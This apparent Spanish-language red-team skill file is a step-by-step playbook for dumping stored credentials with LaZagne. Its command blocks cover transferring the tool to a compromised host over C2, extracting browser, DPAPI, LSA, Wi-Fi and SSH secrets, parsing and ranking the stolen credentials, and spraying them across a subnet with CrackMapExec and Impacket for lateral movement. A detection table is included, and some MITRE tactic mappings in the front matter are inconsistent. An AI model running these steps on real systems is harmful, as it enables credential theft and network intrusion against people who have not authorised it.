---
name: performing-credential-access-with-lazagne
description: Extraer credenciales almacenadas de endpoints comprometidos mediante la herramienta LaZagne
  de postexplotación para recuperar contraseñas de navegadores, bases de datos, almacenes del sistema
  y aplicaciones durante operaciones autorizadas de equipo rojo.
domain: cybersecurity
subdomain: red-teaming
tags:
- red-team
- credential-access
- lazagne
- post-exploitation
- password-recovery
- credential-dumping
- lateral-movement
d3fend_techniques:
- File Metadata Consistency Validation
- Content Format Conversion
- File Content Analysis
- Platform Hardening
- File Format Verification
nist_csf:
- ID.RA-01
- GV.OV-02
- DE.AE-07
mitre_attack:
- T1595
- T1190
- T1059
- T1078
- T1021
mitre_f3:
  tactics:
  - reconnaissance
  - positioning
  - initial-access
  techniques:
  - id: T1555
    name: Credentials from Password Stores
    tactic: reconnaissance
    source: attack
  - id: T1555.003
    name: 'Credentials from Password Stores: Credentials from Web Browsers'
    tactic: reconnaissance
    source: attack
  - id: T1555.005
    name: 'Credentials from Password Stores: Password Managers'
    tactic: reconnaissance
    source: attack
  - id: T1539
    name: Steal Web Session Cookie
    tactic: positioning
    source: attack
  - id: F1006.002
    name: 'Account Takeover: Exposed Login Credential'
    tactic: initial-access
    source: f3
  - id: F1006
    name: Account Takeover
    tactic: initial-access
    source: f3
---
# Acceso a credenciales con LaZagne

## Descripcion general

LaZagne es una herramienta de postexplotacion de codigo abierto disenada para recuperar credenciales almacenadas en sistemas locales. Es compatible con Windows, Linux y macOS, y cuenta con su biblioteca de modulos mas extensa para Windows. LaZagne recupera contrasenas de navegadores (Chrome, Firefox, Edge, Opera), clientes de correo electronico (Outlook, Thunderbird), bases de datos (PostgreSQL, MySQL, SQLite), almacenes del sistema (Administrador de credenciales de Windows, secretos LSA, DPAPI), perfiles Wi-Fi, credenciales de Git y docenas de otras aplicaciones. La herramienta se clasifica en MITRE ATT&CK T1555 (Credenciales de almacenes de contrasenas) y aparece registrada como software S0349. Los equipos rojos utilizan LaZagne despues de obtener el acceso inicial para recopilar credenciales almacenadas que permiten el movimiento lateral y la escalada de privilegios.


## Cuando utilizarlo

- Al realizar evaluaciones de seguridad que impliquen obtener acceso a credenciales con lazagne
- Al seguir procedimientos de respuesta a incidentes relacionados con eventos de seguridad
- Al realizar actividades programadas de pruebas o auditoria de seguridad
- Al validar controles de seguridad mediante pruebas practicas

## Requisitos previos

- Familiaridad con conceptos y herramientas de equipos rojos
- Acceso a un entorno de pruebas o laboratorio para una ejecucion segura
- Python 3.8+ con las dependencias requeridas instaladas
- Autorizacion adecuada para cualquier actividad de prueba

## Objetivos

- Implementar LaZagne en endpoints comprometidos de Windows, Linux o macOS
- Extraer credenciales de todos los almacenes de contrasenas compatibles
- Analizar y priorizar las credenciales recuperadas para el movimiento lateral
- Identificar credenciales de alto valor (administradores de dominio, cuentas de servicio, acceso a la nube)
- Documentar los resultados de la recopilacion de credenciales con un tratamiento adecuado de la evidencia
- Correlacionar las credenciales recuperadas con rutas de ataque de BloodHound

## Mapeo de MITRE ATT&CK

- **T1555** - Credenciales de almacenes de contrasenas
- **T1555.003** - Credenciales de almacenes de contrasenas: credenciales de navegadores web
- **T1555.004** - Credenciales de almacenes de contrasenas: Administrador de credenciales de Windows
- **T1552.001** - Credenciales no protegidas: credenciales en archivos
- **T1552.002** - Credenciales no protegidas: credenciales en el Registro
- **T1003.004** - Volcado de credenciales del sistema operativo: secretos LSA
- **T1539** - Robar cookie de sesión web

## Flujo de trabajo

### Fase 1: Implementacion de LaZagne
1. Transfiera LaZagne al host comprometido:
   ```powershell
   # Pre-compiled executable (Windows)
   # Transfer lazagne.exe via C2 channel or file upload

   # Python version (requires Python on target)
   git clone https://github.com/AlessandroZ/LaZagne.git
   cd LaZagne
   pip install -r requirements.txt
   ```

2. Verifique la capacidad de ejecucion y los privilegios:
   ```powershell
   # Check current user context
   whoami /priv

   # LaZagne works with standard user privileges for user-level stores
   # SYSTEM/Admin privileges needed for DPAPI master keys, LSA secrets, SAM
   ```


### Fase 2: Extraccion completa de credenciales (Windows)
1. Ejecute LaZagne con todos los modulos:
   ```powershell
   # Extract all credentials
   lazagne.exe all

   # Export results to JSON
   lazagne.exe all -oJ

   # Export results to specific file
   lazagne.exe all -oJ -output C:\Temp\creds
   ```

2. Ejecute modulos especificos para una extraccion dirigida:
   ```powershell
   # Browsers only (Chrome, Firefox, Edge, Opera, IE)
   lazagne.exe browsers

   # Windows credential stores
   lazagne.exe windows

   # Database credentials
   lazagne.exe databases

   # Email client credentials
   lazagne.exe mails

   # Wi-Fi passwords
   lazagne.exe wifi

   # Git credentials
   lazagne.exe git

   # System credentials (requires elevated privileges)
   lazagne.exe sysadmin
   ```


### Fase 3: Extraccion de credenciales (Linux)
1. Ejecute LaZagne en objetivos Linux:
   ```bash
   # Full extraction
   python3 laZagne.py all

   # Browser credentials
   python3 laZagne.py browsers

   # System credentials (SSH keys, shadow file with root)
   python3 laZagne.py sysadmin

   # Database credentials
   python3 laZagne.py databases

   # Git credentials
   python3 laZagne.py git
   ```


### Fase 4: Analisis y priorizacion de credenciales
1. Analice la salida JSON para obtener credenciales unicas:
   ```python
   import json
   with open("creds.json") as f:
       results = json.load(f)
   for module in results:
       for entry in module.get("results", []):
           print(f"Source: {entry.get('Category')}")
           print(f"  User: {entry.get('Login', 'N/A')}")
           print(f"  URL/Host: {entry.get('URL', entry.get('Host', 'N/A'))}")
   ```

2. Priorice las credenciales segun su valor:
   - Credenciales de dominio (cuentas de AD) para el movimiento lateral
   - Credenciales de servicios en la nube (consolas de AWS, Azure y GCP)
   - Credenciales de VPN y acceso remoto
   - Credenciales de bases de datos para acceder a datos
   - Credenciales de correo electronico para comprometer el correo empresarial
   - Credenciales de cuentas de servicio para la escalada de privilegios

### Fase 5: Validacion y uso de credenciales
1. Valide las credenciales de dominio recuperadas:
   ```bash
   # Test domain credentials with CrackMapExec
   crackmapexec smb 10.10.10.0/24 -u recovered_user -p 'recovered_pass'

   # Test with Impacket
   smbclient.py domain.local/user:'password'@10.10.10.1
   ```

2. Compare las rutas de BloodHound con los objetivos de alto valor
3. Utilice las credenciales recuperadas para el movimiento lateral o la escalada de privilegios

## Herramientas y recursos

| Herramienta | Proposito | Plataforma |
|------|---------|----------|
| LaZagne | Extraccion de credenciales de multiples fuentes | Windows/Linux/macOS |
| Mimikatz | Volcado de credenciales de LSASS/DPAPI | Windows |
| SharpChrome | Extraccion de credenciales de Chrome (.NET) | Windows |
| SharpDPAPI | Descifrado de credenciales DPAPI | Windows |
| CrackMapExec | Validacion y prueba masiva de credenciales | Linux |
| Impacket | Pruebas remotas de credenciales | Linux (Python) |

## Cobertura de modulos de LaZagne (Windows)

| Categoria | Modulos |
|----------|---------|
| Navegadores | Chrome, Firefox, Edge, Opera, IE, Brave, Vivaldi |
| Correo electronico | Outlook, Thunderbird, Foxmail |
| Bases de datos | PostgreSQL, MySQL, SQLiteDB, Robomongo |
| Administracion del sistema | PuTTY, WinSCP, FileZilla, OpenSSH, RDPManager |
| Windows | Administrador de credenciales, Vault, DPAPI, Autologon |
| WiFi | Contrasenas Wi-Fi almacenadas |
| Git | Git Credential Store, Git Credential Manager |
| SVN | TortoiseSVN |
| Chat | Pidgin, Skype |

## Firmas de deteccion

| Indicador | Metodo de deteccion |
|-----------|-----------------|
| Ejecucion del proceso LaZagne.exe | Monitorizacion de procesos mediante EDR con deteccion basada en hash |
| Acceso a la base de datos SQLite Login Data de Chrome | Monitorizacion del acceso a archivos de almacenes de credenciales del navegador |
| Llamadas a la API DPAPI CryptUnprotectData | Interceptacion de API y trazado ETW |
| Acceso al Administrador de credenciales de Windows | Evento 5379 (lectura del Administrador de credenciales) |
| Enumeracion masiva de almacenes de credenciales | Analisis de comportamiento para detectar patrones de acceso secuencial |
| Interprete de Python accediendo a archivos de credenciales | Registro de bloques de script y auditoria de acceso a archivos |

## Criterios de validacion

- [ ] LaZagne implementado en el endpoint comprometido
- [ ] Extraccion completa de credenciales finalizada (todos los modulos)
- [ ] Credenciales exportadas en formato JSON para su analisis
- [ ] Credenciales recuperadas analizadas y deduplicadas
- [ ] Credenciales de alto valor identificadas y priorizadas
- [ ] Credenciales de dominio validadas contra AD
- [ ] Oportunidades de movimiento lateral identificadas a partir de las credenciales recuperadas
- [ ] Evidencia documentada con procedimientos de tratamiento adecuados
